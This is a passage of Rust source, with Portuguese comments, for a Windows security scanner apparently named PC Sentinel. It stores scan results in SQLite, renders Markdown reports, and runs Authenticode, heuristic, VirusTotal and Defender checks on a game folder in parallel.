        .collect()
}

pub fn effective_findings(findings: &[Finding]) -> Vec<Finding> {
    findings.iter().filter(|f| !f.accepted).cloned().collect()
}

// ------------------------- Banco de estado (scans.db) -------------------------

pub fn open_db(db_path: &Path) -> Result<Connection, String> {
    if let Some(parent) = db_path.parent() {
        let _ = std::fs::create_dir_all(parent);
    }
    let conn = Connection::open(db_path).map_err(|e| format!("sqlite: {e}"))?;
    conn.execute_batch(
        "CREATE TABLE IF NOT EXISTS scans (
            id TEXT PRIMARY KEY,
            target_name TEXT,
            target_path TEXT,
            kind TEXT,
            started_at TEXT,
            finished_at TEXT,
            verdict TEXT,
            summary TEXT,
            report_json TEXT
        );
        CREATE TABLE IF NOT EXISTS accepted_fps (
            key TEXT PRIMARY KEY,
            note TEXT,
            created_at TEXT
        );",
    )
    .map_err(|e| format!("sqlite schema: {e}"))?;
    // Schema migrations are additive. Version 1 records the existing tables;
    // older databases receive the same CREATE IF NOT EXISTS migration once.
    if conn
        .pragma_query_value(None, "user_version", |row| row.get::<_, u32>(0))
        .unwrap_or(0)
        < 1
    {
        conn.pragma_update(None, "user_version", 1u32)
            .map_err(|e| format!("sqlite schema version: {e}"))?;
    }
    Ok(conn)
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanSummaryRow {
    pub id: String,
    pub target_name: String,
    pub target_path: String,
    pub kind: String,
    pub started_at: String,
    pub finished_at: String,
    pub verdict: String,
    pub summary: String,
}

pub fn save_scan_row(
    db_path: &Path,
    row: &ScanSummaryRow,
    report_json: &str,
) -> Result<(), String> {
    let conn = open_db(db_path)?;
    conn.execute(
        "INSERT INTO scans (id, target_name, target_path, kind, started_at, finished_at, verdict, summary, report_json)
         VALUES (?1,?2,?3,?4,?5,?6,?7,?8,?9)
         ON CONFLICT(id) DO UPDATE SET target_name=?2, target_path=?3, kind=?4, started_at=?5, finished_at=?6, verdict=?7, summary=?8, report_json=?9",
        params![row.id, row.target_name, row.target_path, row.kind, row.started_at, row.finished_at, row.verdict, row.summary, report_json],
    ).map_err(|e| e.to_string())?;
    Ok(())
}

pub fn list_scans(db_path: &Path, limit: usize) -> Vec<ScanSummaryRow> {
    let Ok(conn) = open_db(db_path) else {
        return Vec::new();
    };
    let mut stmt = match conn.prepare("SELECT id, target_name, target_path, kind, started_at, finished_at, verdict, summary FROM scans ORDER BY started_at DESC LIMIT ?1") {
        Ok(s) => s, Err(_) => return Vec::new(),
    };
    let rows = stmt
        .query_map(params![limit as i64], |r| {
            Ok(ScanSummaryRow {
                id: r.get(0)?,
                target_name: r.get(1)?,
                target_path: r.get(2)?,
                kind: r.get(3)?,
                started_at: r.get(4)?,
                finished_at: r.get(5)?,
                verdict: r.get(6)?,
                summary: r.get(7)?,
            })
        })
        .ok();
    rows.map(|it| it.filter_map(Result::ok).collect())
        .unwrap_or_default()
}

pub fn latest_scan_for(db_path: &Path, target_path: &str) -> Option<ScanSummaryRow> {
    let conn = open_db(db_path).ok()?;
    conn.query_row(
        "SELECT id, target_name, target_path, kind, started_at, finished_at, verdict, summary FROM scans WHERE lower(target_path) = lower(?1) ORDER BY started_at DESC LIMIT 1",
        params![target_path],
        |r| Ok(ScanSummaryRow {
            id: r.get(0)?, target_name: r.get(1)?, target_path: r.get(2)?, kind: r.get(3)?,
            started_at: r.get(4)?, finished_at: r.get(5)?, verdict: r.get(6)?, summary: r.get(7)?,
        }),
    ).optional().ok().flatten()
}

pub fn get_scan_report(db_path: &Path, id: &str) -> Option<String> {
    let conn = open_db(db_path).ok()?;
    conn.query_row(
        "SELECT report_json FROM scans WHERE id = ?1",
        params![id],
        |r| r.get::<_, String>(0),
    )
    .optional()
    .ok()
    .flatten()
}

pub fn accept_fp(db_path: &Path, key: &str, note: &str) -> Result<(), String> {
    let conn = open_db(db_path)?;
    conn.execute(
        "INSERT INTO accepted_fps (key, note, created_at) VALUES (?1,?2,?3) ON CONFLICT(key) DO UPDATE SET note=?2, created_at=?3",
        params![key.to_lowercase(), note, Local::now().to_rfc3339()],
    ).map_err(|e| e.to_string())?;
    Ok(())
}

pub fn remove_accepted_fp(db_path: &Path, key: &str) -> Result<(), String> {
    let conn = open_db(db_path)?;
    conn.execute(
        "DELETE FROM accepted_fps WHERE key = ?1",
        params![key.to_lowercase()],
    )
    .map_err(|e| e.to_string())?;
    Ok(())
}

pub fn list_accepted_fps(db_path: &Path) -> Vec<(String, String, String)> {
    let Ok(conn) = open_db(db_path) else {
        return Vec::new();
    };
    let mut stmt = match conn
        .prepare("SELECT key, note, created_at FROM accepted_fps ORDER BY created_at DESC")
    {
        Ok(s) => s,
        Err(_) => return Vec::new(),
    };
    let rows = stmt
        .query_map([], |r| {
            Ok((
                r.get::<_, String>(0)?,
                r.get::<_, String>(1)?,
                r.get::<_, String>(2)?,
            ))
        })
        .ok();
    rows.map(|it| it.filter_map(Result::ok).collect())
        .unwrap_or_default()
}

// ------------------------- Relatorio -------------------------

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DefenderSummary {
    pub ran: bool,
    pub detect_only: bool,
    pub exit_code: i32,
    pub detections: Vec<String>,
    pub canceled: bool,
    pub notes: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanReport {
    pub id: String,
    pub target_name: String,
    pub target_path: String,
    pub kind: String,
    pub started_at: String,
    pub finished_at: String,
    pub duration_ms: u128,
    pub verdict: Verdict,
    pub verdict_reason: String,
    pub inventory: InventorySummary,
    pub findings: Vec<Finding>,
    pub vt_results: Vec<VTResult>,
    pub vt_pending_quota: usize,
    pub vt_errors: Vec<String>,
    pub vt_key_present: bool,
    /// A etapa do VirusTotal foi usada neste scan? (o usuario pode desligar).
    ///
    /// Relatorios antigos (sem o campo) assumem `true` (comportamento anterior).
    #[serde(default = "vt_enabled_default")]
    pub vt_enabled: bool,
    #[serde(default)]
    pub vt_checked: usize,
    #[serde(default)]
    pub vt_queue: usize,
    #[serde(default)]
    pub defender: Option<DefenderSummary>,
    #[serde(default)]
    pub dependencies: Option<crate::core::game_deps::DependencyReport>,
    #[serde(default)]
    pub network: Option<crate::core::game_deps::NetworkReport>,
    #[serde(default)]
    pub notes: Vec<String>,
}

/// Valor padrao do campo `vt_enabled` (relatorios antigos: VirusTotal ligado).
fn vt_enabled_default() -> bool {
    true
}

pub fn new_scan_id(target_name: &str) -> String {
    use std::sync::atomic::{AtomicU32, Ordering};
    static SCAN_SEQ: AtomicU32 = AtomicU32::new(0);
    let stamp = Local::now().format("%Y%m%d-%H%M%S-%3f").to_string();
    let slug: String = target_name
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() {
                c.to_ascii_lowercase()
            } else {
                '-'
            }
        })
        .collect();
    let slug: String = slug
        .split('-')
        .filter(|s| !s.is_empty())
        .collect::<Vec<_>>()
        .join("-");
    let suffix: String = if slug.is_empty() {
        "alvo".to_string()
    } else {
        slug.chars().take(24).collect()
    };
    let seq = SCAN_SEQ.fetch_add(1, Ordering::SeqCst) % 1000;
    format!("scan-{stamp}-{suffix}-{seq:03}")
}

pub fn fmt_bytes(n: u64) -> String {
    if n >= 1024 * 1024 * 1024 {
        format!("{:.2} GB", n as f64 / (1024.0 * 1024.0 * 1024.0))
    } else if n >= 1024 * 1024 {
        format!("{:.1} MB", n as f64 / (1024.0 * 1024.0))
    } else if n >= 1024 {
        format!("{:.1} KB", n as f64 / 1024.0)
    } else {
        format!("{n} B")
    }
}

pub fn render_markdown(r: &ScanReport) -> String {
    let mut m = String::new();
    m.push_str(&format!("# PC Sentinel — Relatório de scan\n\n"));
    m.push_str(&format!("- **Alvo:** {} (`{}`)\n- **Tipo:** {}\n- **Início:** {}\n- **Fim:** {}\n- **Duração:** {:.1} s\n",
        r.target_name, r.target_path, r.kind, r.started_at, r.finished_at, r.duration_ms as f64 / 1000.0));
    m.push_str(&format!(
        "- **Veredito:** **{}** — {}\n\n",
        r.verdict.label(),
        r.verdict_reason
    ));
    m.push_str("## Inventário\n\n");
    m.push_str(&format!("- Arquivos: {} ({} )\n- Com hash: {} | pulados por tamanho: {}\n- PEs: {} | scripts: {} | arquivos de risco/VT: {} | fila VT: {}\n- Assinaturas: {} válidas, {} inválidas, {} sem assinatura\n\n",
        r.inventory.total_files, fmt_bytes(r.inventory.total_bytes), r.inventory.hashed_files, r.inventory.skipped_large,
        r.inventory.pe_files, r.inventory.scripts, r.inventory.risk_files, r.inventory.vt_queue_files,
        r.inventory.signed_valid, r.inventory.signed_invalid, r.inventory.unsigned));
    m.push_str(&format!("## Achados ({})\n\n", r.findings.len()));
    if r.findings.is_empty() {
        m.push_str("Nenhum achado heurístico.\n\n");
    }
    for f in &r.findings {
        let acc = if f.accepted {
            " _(aceito como FP)_"
        } else {
            ""
        };
        m.push_str(&format!(
            "- **[{}] {}**{} — {}\n  - {}\n",
            f.severity.label(),
            f.title,
            acc,
            f.detail,
            f.path.clone().unwrap_or_default()
        ));
    }
    m.push_str("\n## VirusTotal\n\n");
    if !r.vt_key_present {
        m.push_str("Chave do VirusTotal não configurada — etapa ignorada.\n\n");
    } else {
        m.push_str(&format!(
            "Consultados: {} | pendentes por cota: {} | erros: {}\n\n",
            r.vt_results.len(),
            r.vt_pending_quota,
            r.vt_errors.len()
        ));
        for v in &r.vt_results {
            m.push_str(&format!(
                "- `{}` — **{}**: {} malicioso(s), {} suspeito(s), {} de {} engines{}\n",
                v.id.chars().take(16).collect::<String>(),
                v.status,
                v.malicious,
                v.suspicious,
                v.undetected,
                v.engines,
                if v.from_cache { " (cache)" } else { "" }
            ));
        }
        for e in &r.vt_errors {
            m.push_str(&format!("- Erro: {e}\n"));
        }
        m.push('\n');
    }
    if let Some(d) = &r.defender {
        m.push_str("## Microsoft Defender\n\n");
        m.push_str(&format!(
            "- Executado: {} | só detectar: {} | código de saída: {} | cancelado: {}\n",
            d.ran, d.detect_only, d.exit_code, d.canceled
        ));
        for det in &d.detections {
            m.push_str(&format!("- Detecção: {det}\n"));
        }
        m.push('\n');
    }
    if let Some(dep) = &r.dependencies {
        m.push_str("## Dependências, ativação e comportamento\n\n");
        m.push_str(&format!("- Executáveis/DLLs analisados: {} | erros de parse: {}\n- Imports: {} de sistema, {} locais, {} ausentes\n- Arquivos de script/ativação analisados: {}\n",
            dep.scanned_pe, dep.parse_errors, dep.imports_summary.system, dep.imports_summary.local, dep.imports_summary.absent, dep.script_files_scanned));
        if !dep.indicators.urls.is_empty() {
            m.push_str("\n### URLs encontradas\n\n");
            for u in dep.indicators.urls.iter().take(80) {
                m.push_str(&format!("- {u}\n"));
            }
        }
        if !dep.indicators.ips.is_empty() {
            m.push_str("\n### IPs encontrados\n\n");
            for ip in dep.indicators.ips.iter().take(80) {
                m.push_str(&format!("- {ip}\n"));
            }
        }
        m.push_str("\n### Achados de dependências/ativação\n\n");
        if dep.findings.is_empty() {
            m.push_str("Nenhum achado.\n");
        }
        for f in &dep.findings {
            m.push_str(&format!(
                "- **[{}] {}** — {}\n  - `{}`\n",
                f.severity.label(),
                f.title,
                f.detail,
                f.path.clone().unwrap_or_default()
            ));
        }
        if !dep.executables.is_empty() {
            m.push_str("\n### Imports por executável\n\n");
            for exe in dep.executables.iter().take(120) {
                let absent: Vec<&str> = exe
                    .imports
                    .iter()
                    .filter(|i| i.kind == "ausente")
                    .map(|i| i.name.as_str())
                    .collect();
                m.push_str(&format!(
                    "- `{}` ({}, {} imports{})\n",
                    exe.rel_path,
                    exe.arch,
                    exe.imports.len(),
                    if absent.is_empty() {
                        String::new()
                    } else {
                        format!("; ausentes: {}", absent.join(", "))
                    }
                ));
            }
        }
        m.push('\n');
    }
    if let Some(net) = &r.network {
        m.push_str("## Rede em execução\n\n");
        m.push_str(&format!(
            "- Modo: {} | duração: {} s | conexões observadas: {} | suspeitas: {}\n",
            net.mode,
            net.duration_secs,
            net.events.len(),
            net.suspicious_count
        ));
        for e in &net.events {
            m.push_str(&format!(
                "- {} (PID {}, {}) → {}:{} {}{}\n",
                e.process,
                e.pid,
                e.protocol,
                e.remote_ip,
                e.remote_port,
                e.hostname.clone().unwrap_or_default(),
                if e.suspicious {
                    format!(" — SUSPEITO: {}", e.reasons.join("; "))
                } else {
                    String::new()
                }
            ));
        }
        for n in &net.notes {
            m.push_str(&format!("- Nota: {n}\n"));
        }
        m.push('\n');
    }
    if !r.notes.is_empty() {
        m.push_str("## Observações\n\n");
        for n in &r.notes {
            m.push_str(&format!("- {n}\n"));
        }
    }
    m
}

/// Grava JSON + Markdown em `reports_dir` (ou pasta informada).
pub fn write_report_files(
    report: &ScanReport,
    reports_dir: &Path,
) -> Result<(PathBuf, PathBuf), String> {
    std::fs::create_dir_all(reports_dir).map_err(|e| e.to_string())?;
    let json_path = reports_dir.join(format!("{}.json", report.id));
    let md_path = reports_dir.join(format!("{}.md", report.id));
    std::fs::write(
        &json_path,
        serde_json::to_string_pretty(report).map_err(|e| e.to_string())?,
    )
    .map_err(|e| e.to_string())?;
    std::fs::write(&md_path, render_markdown(report)).map_err(|e| e.to_string())?;
    Ok((json_path, md_path))
}

/// Persiste o scan no banco + arquivos de relatorio.
pub fn persist_report(
    report: &ScanReport,
    db_path: &Path,
    reports_dir: &Path,
) -> Result<(PathBuf, PathBuf), String> {
    let paths = write_report_files(report, reports_dir)?;
    let row = ScanSummaryRow {
        id: report.id.clone(),
        target_name: report.target_name.clone(),
        target_path: report.target_path.clone(),
        kind: report.kind.clone(),
        started_at: report.started_at.clone(),
        finished_at: report.finished_at.clone(),
        verdict: report.verdict.label().to_string(),
        summary: report.verdict_reason.clone(),
    };
    let json = serde_json::to_string(report).map_err(|e| e.to_string())?;
    save_scan_row(db_path, &row, &json)?;
    Ok(paths)
}

// ------------------------- Orquestracao do scan de jogo -------------------------

/// Numero de etapas macro do scan (usado no texto dinamico do progresso).
pub const SCAN_STAGES: usize = 8;

// ------------------------- Etapas em paralelo -------------------------

/// Estado de uma etapa dentro do grupo que roda ao mesmo tempo.
#[derive(Clone, Debug, Default)]
pub struct StageState {
    /// Nome curto da etapa ("Assinaturas", "Heurísticas", ...).
    pub name: String,
    /// A etapa terminou?
    pub done: bool,
    /// Fracao concluida (0..1).
    pub frac: f32,
    /// Detalhe do contador ("12/40").
    pub detail: String,
}

#[derive(Default)]
struct ParallelInner {
    stages: Vec<StageState>,
}

/// Progresso agregado das etapas que rodam **ao mesmo tempo**.
///
/// As threads de trabalho atualizam este estado compartilhado (mutex + condvar);
/// a thread principal le o estado e chama o callback de progresso — que nao e
/// `Send` e por isso nunca e chamado de dentro das threads.
#[derive(Clone)]
pub struct ParallelProgress {
    inner: Arc<(Mutex<ParallelInner>, Condvar)>,
}

impl ParallelProgress {
    /// Cria o agregador com uma etapa por nome (a ordem e a ordem canonica).
    pub fn new(names: &[&str]) -> Self {
        let stages = names
            .iter()
            .map(|n| StageState {
                name: (*n).to_string(),
                done: false,
                frac: 0.0,
                detail: String::new(),
            })
            .collect();
        Self {
            inner: Arc::new((Mutex::new(ParallelInner { stages }), Condvar::new())),
        }
    }

    /// Atualiza o estado de uma etapa.
    pub fn update(&self, idx: usize, frac: f32, detail: &str, done: bool) {
        let (m, cv) = &*self.inner;
        {
            let mut g = m.lock().unwrap_or_else(|e| e.into_inner());
            if let Some(s) = g.stages.get_mut(idx) {
                s.frac = frac.clamp(0.0, 1.0);
                if !detail.is_empty() {
                    s.detail = detail.to_string();
                }
                if done {
                    s.done = true;
                }
            }
        }
        cv.notify_all();
    }

    /// Marca a etapa como concluida (usado quando a thread termina).
    pub fn finish(&self, idx: usize, detail: &str) {
        self.update(idx, 1.0, detail, true);
    }

    /// Snapshot do estado das etapas.
    pub fn snapshot(&self) -> Vec<StageState> {
        let (m, _) = &*self.inner;
        let g = m.lock().unwrap_or_else(|e| e.into_inner());
        g.stages.clone()
    }
}

/// Texto do progresso agregado ("Em paralelo: Assinaturas 12/40 · VirusTotal").
///
/// As etapas concluidas viram "ok"; as ativas mostram o contador; as que ainda
/// nao comecaram aparecem so com o nome (para o usuario ver o que vem).
pub fn aggregate_stage_text(states: &[StageState]) -> String {
    let parts: Vec<String> = states
        .iter()
        .map(|s| {
            if s.done {
                format!("{} ok", s.name)
            } else if s.detail.is_empty() {
                s.name.clone()
            } else {
                format!("{} {}", s.name, s.detail)
            }
        })
        .collect();
    if parts.is_empty() {
        "Em paralelo".to_string()
    } else {
        format!("Em paralelo: {}", parts.join(" · "))
    }
}

/// Fracao total concluida do grupo paralelo (0..1).
pub fn aggregate_stage_frac(states: &[StageState]) -> f32 {
    if states.is_empty() {
        return 1.0;
    }
    let sum: f32 = states
        .iter()
        .map(|s| if s.done { 1.0 } else { s.frac })
        .sum();
    (sum / states.len() as f32).clamp(0.0, 1.0)
}

/// Mensagem de etapa macro do scan: "Etapa 3/8: ...".
pub fn stage_msg(stage: usize, text: &str) -> String {
    format!("Etapa {stage}/{SCAN_STAGES}: {text}")
}

/// Checagem de cancelamento padronizada (todas as etapas devolvem a mesma mensagem).
pub fn check_cancel(task: Option<&TaskCtx>) -> Result<(), String> {
    if task.map(|t| t.cancelled()).unwrap_or(false) {
        return Err("cancelado".into());
    }
    Ok(())
}

#[derive(Debug, Clone)]
pub struct GameScanOptions {
    pub run_defender: bool,
    /// `true` => MpCmdRun com `-DisableRemediation` (somente detectar; padrão para pastas de jogo).
    pub defender_detect_only: bool,
    pub run_vt: bool,
    pub run_deps: bool,
    pub verify_authenticode: bool,
}

impl Default for GameScanOptions {
    fn default() -> Self {
        Self {
            run_defender: true,
            defender_detect_only: true,
            run_vt: true,
            run_deps: true,
            verify_authenticode: true,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct GameScanOutcome {
    pub report: ScanReport,
    pub json_path: Option<String>,
    pub md_path: Option<String>,
    pub persist_error: Option<String>,
}

/// Orquestra o scan completo de um jogo: inventario + Authenticode + heuristicas + VirusTotal +
/// dependencias/ativacao + Defender (opcional) -> veredito + relatorios + banco.
#[allow(clippy::too_many_arguments)]
pub fn run_game_scan_into(
    cfg: &Config,
    target_name: &str,
    root: &Path,
    opts: &GameScanOptions,
    db_path: &Path,
    reports_dir: &Path,
    task: Option<&TaskCtx>,
    progress: &mut dyn FnMut(usize, usize, &str),
    log: &mut dyn FnMut(&str),
) -> Result<GameScanOutcome, String> {
    if !root.is_dir() {
        return Err(format!("pasta do jogo nao encontrada: {}", root.display()));
    }
    let started_at = Local::now().to_rfc3339();
    let t0 = std::time::Instant::now();
    let id = new_scan_id(target_name);
    let include_all = cfg.get_bool("vt_include_all_files");
    let mut notes: Vec<String> = Vec::new();

    // 1. Inventario + hash
    log(&format!("Inventariando arquivos de {}...", root.display()));
    progress(
        1,
        SCAN_STAGES,
        &stage_msg(1, "Inventariando arquivos e calculando SHA-256"),
    );
    check_cancel(task)?;
    let inv_opts = ScanOptions {
        hash_max_bytes: 0,
        include_all_vt: include_all,
        skip_authenticode: true,
    };
    let mut entries = collect_inventory(root, &inv_opts, task, progress)?;
    check_cancel(task)?;
    progress(1, SCAN_STAGES, &stage_msg(1, "Inventário concluído"));

    // ------------------------------------------------------------------
    // ETAPAS EM PARALELO
    //
    // Depois do inventario (que alimenta todas as demais), as etapas
    // independentes rodam **ao mesmo tempo**:
    //   0) Assinaturas Authenticode   2) VirusTotal (fila de hashes)
    //   1) Heuristicas locais         3) Microsoft Defender
    //
    // A analise de dependencias depende das assinaturas (o mapa `sig_map`) e a
    // parte das heuristicas que olha a assinatura tambem: por isso essa parte
    // roda depois, junto com o resumo do inventario. O resultado final e
    // identico ao do fluxo sequencial.
    // ------------------------------------------------------------------
    let stage_names = ["Assinaturas", "Heurísticas", "VirusTotal", "Defender"];
    let pp = ParallelProgress::new(&stage_names);
    let tctx = task.cloned();

    // Os Executaveis a validar (assinaturas).
    let pe_paths: Vec<PathBuf> = if opts.verify_authenticode {
        entries
            .iter()
            .filter(|e| e.is_pe && is_pe_ext(&e.ext))
            .map(|e| e.path.clone())
            .collect()
    } else {
        Vec::new()
    };

    // Fila do VirusTotal (calculada antes das threads: so depende do inventario).
    let scan_cap = cfg.get_i64("vt_scan_cap").max(1) as usize;
    let vt_items: Vec<(String, Option<PathBuf>)> = if opts.run_vt {
        entries
            .iter()
            .filter(|e| !e.sha256.is_empty() && (include_all || e.risk))
            .map(|e| (e.sha256.clone(), Some(e.path.clone())))
            .collect()
    } else {
        Vec::new()
    };
    let vt_key_configured = crate::core::virustotal::has_vt_key(cfg);
    let vt_key_present = opts.run_vt && vt_key_configured;
    let allow_upload = cfg.get_bool("vt_allow_upload");

    // Copias das opcoes e do contexto para cada thread.
    let opts_auth = opts.clone();
    let opts_vt = opts.clone();
    let opts_def = opts.clone();
    let cfg_vt = cfg.clone();
    let db_path_vt = db_path.to_path_buf();
    let root_def = root.to_path_buf();
    let vt_items_clone = vt_items.clone();

    let pp_auth = pp.clone();
    let pp_heur = pp.clone();
    let pp_vt = pp.clone();
    let pp_def = pp.clone();
    let tctx_auth = tctx.clone();
    let tctx_vt = tctx.clone();
    let tctx_def = tctx.clone();

    log("Iniciando as verificações em paralelo (assinaturas, heurísticas, VirusTotal e Defender)…");
    progress(
        1,
        SCAN_STAGES,
        &stage_msg(
            1,
            "Verificações em paralelo: assinaturas, heurísticas, VirusTotal e Defender",
        ),
    );

    let parallel = std::thread::scope(|scope| {
        // Borrow imutavel do inventario (liberado no fim do escopo).
        let entries_ref = &entries;
        // 0) Assinaturas Authenticode
        let h_auth = scope.spawn(move || -> Result<HashMap<String, String>, String> {
            if !opts_auth.verify_authenticode {
                pp_auth.finish(0, "desativado");
                return Ok(HashMap::new());
            }
            if pe_paths.is_empty() {
                pp_auth.finish(0, "nenhum executável");
                return Ok(HashMap::new());
            }
            let task_c = tctx_auth;
            let pp_c = pp_auth.clone();
            let mut prog = |d: usize, t: usize, _texto: &str| {
                let frac = if t > 0 { d as f32 / t as f32 } else { 0.0 };
                pp_c.update(0, frac, &format!("{d}/{t}"), false);
            };
            let r = authenticode_batch_with_progress(&pe_paths, task_c.as_ref(), &mut prog);
            match r {
                Ok(map) => {
                    pp_auth.finish(0, &format!("{} arquivo(s)", map.len()));
                    Ok(map)
                }
                Err(e) => {
                    pp_auth.finish(0, "erro");
                    Err(e)
                }
            }
        });

        // 1) Heuristicas locais (a parte que nao depende da assinatura)
        let h_heur = scope.spawn(move || -> Vec<Finding> {
            let f = heuristic_findings_pre(entries_ref);
            pp_heur.finish(1, &format!("{} achado(s)", f.len()));
            f
        });

        // 2) VirusTotal (fila de hashes)
        let h_vt = scope.spawn(move || -> crate::core::virustotal::VTQueueReport {
            if !opts_vt.run_vt {
                pp_vt.finish(2, "desativado");
                return Default::default();
            }
            if !vt_key_configured {
                pp_vt.finish(2, "sem chave");
                return Default::default();
            }
            if vt_items_clone.is_empty() {
                pp_vt.finish(2, "fila vazia");
                return Default::default();
            }
            let client = match VTClient::from_config(&cfg_vt, db_path_vt) {
                Ok(c) => c,
                Err(_) => {
                    pp_vt.finish(2, "sem cliente");
                    return Default::default();
                }
            };
            let task_c = tctx_vt;
            let pp_c = pp_vt.clone();
            let mut prog = |d: usize, t: usize, _texto: &str| {
                let frac = if t > 0 { d as f32 / t as f32 } else { 0.0 };
                pp_c.update(2, frac, &format!("{d}/{t}"), false);
            };
            let rep = crate::core::virustotal::scan_hashes(
                &client,
                &vt_items_clone,
                scan_cap,
                allow_upload,
                task_c.as_ref(),
                &mut prog,
            );
            pp_vt.finish(2, &format!("{} consultada(s)", rep.checked));
            rep
        });

        // 3) Microsoft Defender (somente deteccao por padrao)
        let h_def = scope.spawn(move || -> Option<windows_tools::ScanOutcome> {
            if !opts_def.run_defender {
                pp_def.finish(3, "desativado");
                return None;
            }
            let task_c = tctx_def;
            let pp_c = pp_def.clone();
            let mut logf = |l: &str| {
                if let Some(t) = &task_c {
                    t.log(l);
                }
            };
            pp_c.update(3, 0.2, "executando", false);
            let out = windows_tools::defender_scan(
                "Custom",
                Some(&root_def),
                opts_def.defender_detect_only,
                task_c.as_ref(),
                &mut logf,
            );
            pp_def.finish(3, "concluído");
            out.ok()
        });

        // Aguarda as threads (o scope garante que nenhuma fica orfa) e mantem o
        // progresso agregado atualizado.
        loop {
            let states = pp.snapshot();
            let frac = aggregate_stage_frac(&states);
            let texto = aggregate_stage_text(&states);
            progress(1 + (frac * 4.0).floor() as usize, SCAN_STAGES, &texto);
            if h_auth.is_finished()
                && h_heur.is_finished()
                && h_vt.is_finished()
                && h_def.is_finished()
            {
                break;
            }
            std::thread::sleep(Duration::from_millis(200));
        }
        (
            h_auth
                .join()
                .unwrap_or_else(|_| Err("falha na etapa de assinaturas".into())),
            h_heur.join().unwrap_or_default(),
            h_vt.join().unwrap_or_default(),
            h_def.join().unwrap_or_default(),
        )
    });

    let (sig_res, heur_pre, vt_rep, def_out) = parallel;

    // Assinaturas Authenticode (resultado da etapa paralela).
    let sig_map: HashMap<String, String> = match sig_res {
        Ok(m) => m,
        Err(e) if e == "cancelado" => return Err("cancelado".into()),
        Err(e) => {
            notes.push(format!("Validação Authenticode falhou: {e}"));
            HashMap::new()
        }
    };
    if !opts.verify_authenticode {
        notes.push("Validação Authenticode desativada neste scan.".into());
    }
    for e in &mut entries {
        if let Some(sig) = sig_map.get(&e.path.to_string_lossy().to_string()) {
            e.signature = Some(sig.clone());
        }
    }

    // Um cancelamento durante o grupo paralelo aborta o scan inteiro (sem
    // salvar relatorio parcial).
    check_cancel(task)?;

    // VirusTotal (resultado da etapa paralela).
    let vt_results: Vec<VTResult> = vt_rep.results.clone();
    let vt_pending_quota = vt_rep.pending_quota;
    let vt_errors: Vec<String> = vt_rep.errors.clone();
    let vt_checked = vt_rep.checked;
    if !opts.run_vt {
        notes.push("Consulta ao VirusTotal desabilitada neste scan.".into());
    } else if !vt_key_configured {
        notes.push("Chave do VirusTotal não configurada — consulta por hash não executada.".into());
    } else if !vt_items.is_empty() {
        let capped_out = vt_items.len().saturating_sub(scan_cap);
        if capped_out > 0 {
            notes.push(format!(
                "{capped_out} de {} arquivo(s) da fila do VirusTotal ficaram fora do teto de {scan_cap} por scan (vt_scan_cap) e não foram consultados; aumente o teto em Configurações se quiser cobertura completa.",
                vt_items.len()
            ));
        }
    }

    // Findings: a ordem de combinacao e a mesma de antes (heuristicas, VT e
    // dependencias) para o relatorio final ficar identico ao sequencial.
    let mut findings = heur_pre;
    findings.extend(heuristic_findings_signature(&entries));
    findings.extend(vt_findings(&entries, &vt_results));

    // ------------------------------------------------------------------
    // Etapas que dependem das assinaturas: dependencias + resumo do inventario
    // ------------------------------------------------------------------
    progress(
        6,
        SCAN_STAGES,
        &stage_msg(6, "Analisando dependências, ativadores e scripts"),
    );
    let empty_sigs: HashMap<String, String> = HashMap::new();
    let sig_arg: Option<&HashMap<String, String>> = if opts.verify_authenticode {
        Some(&sig_map)
    } else {
        Some(&empty_sigs)
    };
    let mut dependencies = None;
    let mut deps_notes: Vec<String> = Vec::new();
    let deps_task = task.cloned();
    let deps_root = root.to_path_buf();
    let sig_arg_owned = sig_arg.cloned();
    let run_deps = opts.run_deps;
    let dep_res = std::thread::scope(|scope| {
        // Borrow imutavel do inventario ja com as assinaturas aplicadas.
        let entries_ref = &entries;
        // Ultimo texto de progresso da etapa de dependencias (a thread nao pode
        // chamar o callback do scan, que nao e `Send`).
        let deps_msg = Arc::new(Mutex::new(String::new()));
        let deps_msg_c = deps_msg.clone();
        let h_deps = scope.spawn(move || -> Result<Option<DependencyReport>, String> {
            if !run_deps {
                return Ok(None);
            }
            let msg = deps_msg_c;
            let mut prog = |_d: usize, _t: usize, texto: &str| {
                if let Ok(mut g) = msg.lock() {
                    *g = texto.to_string();
                }
            };
            game_deps::analyze_dependencies(
                &deps_root,
                sig_arg_owned.as_ref(),
                deps_task.as_ref(),
                &mut prog,
            )
            .map(Some)
        });
        // O resumo do inventario e rapido: roda junto com as dependencias.
        let h_inv = scope.spawn(move || -> InventorySummary {
            let mut inv = InventorySummary {
                total_files: entries_ref.len(),
                ..Default::default()
            };
            for e in entries_ref.iter() {
                inv.total_bytes += e.size;
                if e.hashed {
                    inv.hashed_files += 1;
                } else {
                    inv.skipped_large += 1;
                }
                if e.is_pe {
                    inv.pe_files += 1;
                }
                if e.risk {
                    inv.risk_files += 1;
                }
                if is_script_ext(&e.ext) {
                    inv.scripts += 1;
                }
                if ARCHIVE_EXTS.contains(&e.ext.as_str()) {
                    inv.archives += 1;
                }
                match e.signature.as_deref() {
                    Some("Valid") => inv.signed_valid += 1,
                    Some("NotSigned") => inv.unsigned += 1,
                    Some(_) => inv.signed_invalid += 1,
                    None => {}
                }
            }
            inv
        });
        let dep = h_deps
            .join()
            .unwrap_or_else(|_| Err("falha na análise de dependências".into()));
        let inv = h_inv.join().unwrap_or_default();
        (dep, inv, deps_msg)
    });
    let (dep_res, inv, deps_msg) = dep_res;
    let deps_texto = deps_msg.lock().map(|g| g.clone()).unwrap_or_default();
    if !deps_texto.is_empty() {
        progress(6, SCAN_STAGES, &stage_msg(6, &deps_texto));
    }
    match dep_res {
        Ok(dep) => {
            if let Some(dep) = dep {
                findings.extend(dep.findings.iter().cloned());
                dependencies = Some(dep);
            }
        }
        Err(e) if e == "cancelado" => return Err("cancelado".into()),
        Err(e) => deps_notes.push(format!("Análise de dependências/comportamento falhou: {e}")),
    }
    check_cancel(task)?;

    // 7. Microsoft Defender (resultado da etapa paralela)
    progress(
        7,
        SCAN_STAGES,
        &stage_msg(7, "Consolidando o resultado do Microsoft Defender"),
    );
    let mut defender: Option<DefenderSummary> = None;
    let mut defender_ran = false;
    let mut defender_detected = false;
    if opts.run_defender {
        match def_out {
            Some(out) => {
                if out.canceled {
                    return Err("cancelado".into());
                }
